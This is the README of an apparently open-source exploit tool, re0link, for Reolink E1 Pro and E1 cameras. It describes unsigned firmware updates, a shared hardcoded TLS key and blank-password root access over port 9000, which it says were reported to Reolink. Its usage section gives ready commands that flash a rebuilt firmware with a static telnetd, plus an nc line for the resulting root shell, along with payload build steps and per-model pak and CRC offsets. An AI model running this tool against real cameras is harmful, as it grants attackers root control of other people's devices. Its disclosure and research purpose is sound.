# re0link

Reolink E1 Pro / E1 bugs, reported to Reolink in December 2026. All reproduce
from public firmware.

1. **Unsigned firmware update (CWE-347).** The updater checks only the pak
   magic, board ID, and CRC-32 — no signature, no secure boot, and "version
   differs" allows downgrades.
2. **Shared TLS key (CWE-321).** Every image ships the same hardcoded HTTPS key
   and self-signed certificate, shared across 67 products.
3. **Out-of-the-box root over port 9000 (Baichuan).** A fresh camera has a
   blank admin password and only TCP 9000 open, and the unsigned pak upload is
   reachable over Baichuan cmd 67.

## Usage

Root a factory-fresh E1 Pro or E1 (downloads the matching firmware, rebuilds it
with a 1 KB static telnetd, flashes it):

```bash
uv run main.py root <camera-ip>
sleep 60
nc <camera-ip> 23   # uid=0(root)
```

The pak layout is picked from the stock pak itself (see Models below).

### Models

| Model | Hardware | Pak layout | CRC range |
|---|---|---|---|
| E1 Pro | `IPC_NT1NA45MP` (Novatek) | UBI `app` volume + rootfs | `data[0x728:]` + u32(2) + `data[0xC:0x34C]` |
| E1 | `IPC_MS4NO24MPW` (SigmaStar SSC375) | plain squashfs `rootfs` | `data[0x584:]` + u32(2) + `data[0x0C:0x28C]` |

Other entry points:

```bash
uv run main.py probe <camera-ip>                 # read-only VersionInfo
uv run main.py pak build-pwn <stock.pak> out.pak # build pak only
uv run main.py tls <image>                       # TLS key md5
uv run main.py pak list|extract|build <pak> ...  # pak tool
```

## Payload

`ttd` is a 1 KB static ARM telnetd (`ttd.c`) that runs at boot and serves a
root shell on port 23. `main.py` builds it on first use; to build it manually:

```bash
arm-linux-gnueabihf-gcc -nostdlib -static -Os -s -fno-ident -Wl,--build-id=none -o ttd ttd.c
```

A prebuilt `ttd` is attached to the [latest release](https://github.com/jwmoss/re0link/releases/latest)
for hosts without an ARM cross-compiler.

Building needs `mksquashfs`, `unsquashfs`, and `ubinize` (mtd-utils) plus the
cross-compiler (`arm-linux-gnueabihf-gcc`, or set `CC`); `main.py` declares
`pycryptodome`. Baichuan framing/crypto ported from
[reolink_aio](https://github.com/starkillerOG/reolink_aio) (MIT).
